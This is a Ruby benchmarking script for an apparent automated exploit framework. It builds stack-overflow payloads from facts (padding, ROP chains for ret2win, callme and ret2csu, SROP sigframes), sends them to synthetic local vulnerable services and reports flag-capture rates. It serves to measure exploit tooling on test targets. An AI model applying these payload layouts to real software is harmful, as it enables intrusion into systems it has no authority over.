#!/usr/bin/env ruby
# frozen_string_literal: true

# A1 (Lictor half): a reproducible measure of Lictor's BUILD and DELIVERY
# success against the SYNTHETIC vulnerable services of
# spec/support/vuln_server.rb.
#
# For each family: Augure is asked for its decision over the facts, the
# builder-delivered executor assembles the payload FROM FACTS, delivers it
# over a socket to a freshly forked service, and reads the flag back.
#
#   build    = the builder produced bytes (typed failure otherwise)
#   delivery = the synthetic service printed its FLAG{synthetic_*} literal
#
# WHAT THIS IS NOT. The targets are synthetic, written by us, and every one
# of them is IN-SAMPLE: the layouts, the facts and the services were
# authored together. A 100% here is a capability/coverage measure (does
# the build+deliver pipeline work end to end for this family?), NOT an
# accuracy estimate for unseen binaries. Lictor never selects a technique:
# the technique each family is delivered under is the one Augure decided
# when that decision matches, else the family's declared (operator-named)
# technique; the decision column reports which.
#
# Usage:
#   bundle exec ruby tools/delivery_rate.rb            # print the report
#   bundle exec ruby tools/delivery_rate.rb --write    # regenerate docs/delivery-rate.md
#   bundle exec ruby tools/delivery_rate.rb --trials N # (default 5)

$LOAD_PATH.unshift File.expand_path("../lib", __dir__)
require "lictor"
require_relative "../spec/support/vuln_server"

module DeliveryRate
  ROOT = File.expand_path("..", __dir__)
  REPORT = File.join(ROOT, "docs", "delivery-rate.md")
  DEFAULT_TRIALS = 5
  # Augure samples its ranking; a fixed seed makes the decision column reproducible.
  DECISION_SEED = 42
  FLAG_RE = 'FLAG\{synthetic_[a-z_]+\}'

  # A synthetic layout "pack": the slot sequence is DATA (the same shape a
  # pack's build: section has), never code.
  Layout = Struct.new(:technique, :layout) do
    def build = {"technique" => technique, "layout" => layout}
  end

  # name: the synthetic service; technique: the family's declared
  # technique (the layout key); flag: the literal it must print.
  Family = Struct.new(:name, :technique, :flag, :server, :facts, :layout)

  # Techniques Augure can decide that Lictor has NO end-to-end delivery
  # for (no synthetic service, no wired layout). Reported "not built";
  # never counted as a success, never counted in the rates.
  NOT_BUILT = %w[
    heap_tcache heap_fastbin heap_overwrite uaf_tcache
    fmtstr_write got_overwrite ret2libc ret2dlresolve stack_pivot shellcode
  ].freeze

  def self.families
    off = ->(bin) { ->(n) { VulnServer.sym_offset(bin, n) } }
    callme_arg = %w[const:1229951820656388778 const:2459734758903692219 const:3689517697150995660]
    callme_call = lambda do |fn|
      ["gadget:pop_rdi_ret", callme_arg[0], "gadget:pop_rsi_r15_ret", callme_arg[1], "const:0",
        "gadget:pop_rdx_ret", callme_arg[2], "plt_addr:#{fn}"]
    end
    pad = %w[padding measured_offset]
    base = %(nx("true").\npie("false").\ncanary("false").\nvuln("sof").\n)
    pie_base = %(nx("true").\npie("true").\ncanary("false").\nvuln("sof").\n)

    [
      Family.new(name: "ret2win", technique: "ret2func", flag: "FLAG{synthetic_builder_win}",
        server: -> { VulnServer.ret2win },
        facts: ->(b) { base + %(target_function("true").\nwin_symbol("win", #{off.call(b).call("win")}).\n) },
        layout: [pad, %w[qword win]]),
      Family.new(name: "pie_leak", technique: "pie_strike", flag: "FLAG{synthetic_pie_win}",
        server: -> { VulnServer.pie_leak },
        facts: lambda { |b|
          o = off.call(b)
          pie_base + %(sym_addr("vuln", #{o.call("vuln")}).\nsym_addr("win", #{o.call("win")}).\n)
        },
        layout: [pad, %w[qword leak:win]]),
      Family.new(name: "callme", technique: "callme", flag: "FLAG{synthetic_callme}",
        server: -> { VulnServer.callme },
        facts: lambda { |b|
          o = off.call(b)
          base + %(gadget("pop_rdi_ret", #{o.call("g_pop_rdi")}).\n) +
            %(gadget("pop_rsi_r15_ret", #{o.call("g_pop_rsi_r15")}).\n) +
            %(gadget("pop_rdx_ret", #{o.call("g_pop_rdx")}).\n) +
            %w[one two three].zip(%w[stage_one stage_two stage_three]).map { |n, s|
              %(plt_addr("callme_#{n}", #{o.call(s)}).\n)
            }.join
        },
        layout: [pad, ["chain", *callme_call.call("callme_one"), *callme_call.call("callme_two"),
          *callme_call.call("callme_three")]]),
      Family.new(name: "ret2csu", technique: "ret2csu", flag: "FLAG{synthetic_csu}",
        server: -> { VulnServer.ret2csu },
        facts: lambda { |b|
          o = off.call(b)
          base + %(gadget("csu_popper", #{o.call("csu_popper")}).\n) +
            %(gadget("csu_caller", #{o.call("csu_mov")}).\ngadget("csu_mov", #{o.call("csu_mov")}).\n) +
            %(sym_addr("fnptr", #{o.call("fnptr")}).\n)
        },
        layout: [pad, ["chain", "gadget:csu_popper", "const:0", "const:1", "sym:fnptr",
          "const:305419896", "const:4919300635398299101", "const:6149083573645602542", "gadget:csu_mov"]]),
      Family.new(name: "srop", technique: "srop", flag: "FLAG{synthetic_srop}",
        server: -> { VulnServer.srop },
        facts: lambda { |b|
          o = off.call(b)
          base + %(gadget("sigreturn", #{o.call("g_sigret")}).\n) +
            %(gadget("syscall_ret", #{o.call("g_syscall")}).\ngadget("syscall", #{o.call("g_syscall")}).\n) +
            %(sym_addr("flagstr", #{o.call("flagstr")}).\nsym_addr("scratch", #{o.call("scratch")}).\n)
        },
        layout: [pad, %w[chain gadget:sigreturn],
          ["sigframe", "rip=gadget:syscall", "rax=const:1", "rdi=const:1", "rsi=sym:flagstr",
            "rdx=const:21", "rsp=sym:scratch+256"]]),
      Family.new(name: "srop_pie_leak", technique: "srop", flag: "FLAG{synthetic_srop}",
        server: -> { VulnServer.srop_pie_leak },
        facts: lambda { |b|
          o = off.call(b)
          pie_base + %w[vuln g_sigret g_syscall flagstr scratch].map { |n| %(sym_addr("#{n}", #{o.call(n)}).\n) }.join
        },
        layout: [pad, %w[chain leak:g_sigret],
          ["sigframe", "rip=leak:g_syscall", "rax=const:1", "rdi=const:1", "rsi=leak:flagstr",
            "rdx=const:21", "rsp=leak:scratch"]])
    ]
  end

  # One family, `trials` fresh connections. Returns a result row.
  def self.measure(family, trials)
    bin = family.server.call
    facts = family.facts.call(bin)
    decision = Lictor::Handoff.plan(facts: facts, seed: DECISION_SEED)
    decided = decision[:selected]
    agrees = decided == family.technique
    # Lictor consumes the decision: when Augure decided this family's
    # technique, its constraints ride along. Otherwise the family's
    # declared technique is delivered with NO constraints, and the report
    # says so (the decision column).
    technique = family.technique
    constraints = agrees ? decision[:constraints] : []
    pack = Layout.new(technique, family.layout)

    server, port, thread = VulnServer.serve(bin)
    built = delivered = 0
    reasons = Hash.new(0)
    begin
      trials.times do
        r = Lictor::BuilderExecutor.new.execute(target: "127.0.0.1:#{port}", technique: technique,
          facts: facts, binary: bin, packs: [pack], constraints: constraints, flag_regex: FLAG_RE)
        built += 1 if r[:build]
        if r[:success] && r[:flag] == family.flag
          delivered += 1
        else
          reasons[r[:reason].to_s] += 1
        end
      end
    ensure
      VulnServer.stop(server, thread)
    end
    {name: family.name, technique: technique, decided: decided, agrees: agrees,
     trials: trials, built: built, delivered: delivered, failures: reasons}
  end

  def self.run(trials: DEFAULT_TRIALS)
    families.map { |f| measure(f, trials) }
  end

  def self.pct(n, d) = d.zero? ? "n/a" : format("%.0f%%", 100.0 * n / d)

  def self.decision_cell(row)
    return "agrees (`#{row[:decided]}`)" if row[:agrees]

    "differs (Augure: `#{row[:decided] || "none"}`)"
  end

  def self.render(rows)
    total_t = rows.sum { |r| r[:trials] }
    total_b = rows.sum { |r| r[:built] }
    total_d = rows.sum { |r| r[:delivered] }
    lines = []
    lines << "# Delivery rate (synthetic targets)"
    lines << ""
    lines << "<!-- Generated by tools/delivery_rate.rb --write. Do not edit by hand;"
    lines << "     spec/delivery_rate_spec.rb fails when this file drifts. -->"
    lines << ""
    lines << "## What this measures, and what it does not"
    lines << ""
    lines << "This is a **capability and coverage** measure, not an accuracy"
    lines << "estimate. Every target below is a **synthetic**, **in-sample** service:"
    lines << "inline C written for this repository (`spec/support/vuln_server.rb`),"
    lines << "serving a `FLAG{synthetic_*}` literal we invented, with layouts and"
    lines << "facts authored alongside it. A high rate here says only that the"
    lines << "build-and-deliver pipeline works end to end for that family on these"
    lines << "services. It says **nothing** about how Lictor would fare on unseen or"
    lines << "real binaries, and must not be quoted as such."
    lines << ""
    lines << "- **build**: the builder assembled a payload from facts (a typed"
    lines << "  failure otherwise)."
    lines << "- **delivery**: the payload was sent over a socket to a freshly forked"
    lines << "  service, which printed its flag."
    lines << "- **decision**: whether Augure, given the same facts, selects the"
    lines << "  technique the family is delivered under. Lictor never selects a"
    lines << "  technique; when Augure's decision differs, the family's declared"
    lines << "  technique is delivered without Augure's constraints. The decision"
    lines << "  column is context, not part of Lictor's rates."
    lines << ""
    lines << "## Per-family results (#{rows.first[:trials]} fresh connections each)"
    lines << ""
    lines << "| Family | Technique | Decision | Build | Delivery |"
    lines << "| --- | --- | --- | --- | --- |"
    rows.each do |r|
      lines << "| #{r[:name]} | `#{r[:technique]}` | #{decision_cell(r)} | " \
               "#{r[:built]}/#{r[:trials]} (#{pct(r[:built], r[:trials])}) | " \
               "#{r[:delivered]}/#{r[:trials]} (#{pct(r[:delivered], r[:trials])}) |"
    end
    lines << "| **all built families** | | | #{total_b}/#{total_t} (#{pct(total_b, total_t)}) | " \
             "#{total_d}/#{total_t} (#{pct(total_d, total_t)}) |"
    failing = rows.select { |r| r[:failures].any? }
    unless failing.empty?
      lines << ""
      lines << "Failure reasons:"
      failing.each { |r| lines << "- #{r[:name]}: #{r[:failures].map { |k, v| "#{k} x#{v}" }.join(", ")}" }
    end
    lines << ""
    lines << "## Not built"
    lines << ""
    lines << "Techniques Augure can decide for which Lictor has no end-to-end"
    lines << "delivery (no synthetic service, no wired layout). They are **not"
    lines << "built** and are excluded from the rates above; they are never"
    lines << "counted as successes."
    lines << ""
    NOT_BUILT.each { |t| lines << "- `#{t}`" }
    lines << ""
    lines << "## Reproduce"
    lines << ""
    lines << "```sh"
    lines << "bundle exec ruby tools/delivery_rate.rb          # print"
    lines << "bundle exec ruby tools/delivery_rate.rb --write  # regenerate this file"
    lines << "```"
    lines << ""
    lines.join("\n")
  end

  def self.main(argv)
    trials = DEFAULT_TRIALS
    write = false
    until argv.empty?
      case (a = argv.shift)
      when "--write" then write = true
      when "--trials" then trials = Integer(argv.shift)
      when "-h", "--help"
        puts "Usage: ruby tools/delivery_rate.rb [--write] [--trials N]"
        return 0
      else
        warn "unknown argument: #{a}"
        return 2
      end
    end
    report = render(run(trials: trials))
    if write
      File.write(REPORT, report)
      puts "wrote #{REPORT}"
    else
      puts report
    end
    0
  end
end

exit(DeliveryRate.main(ARGV.dup)) if $PROGRAM_NAME == __FILE__
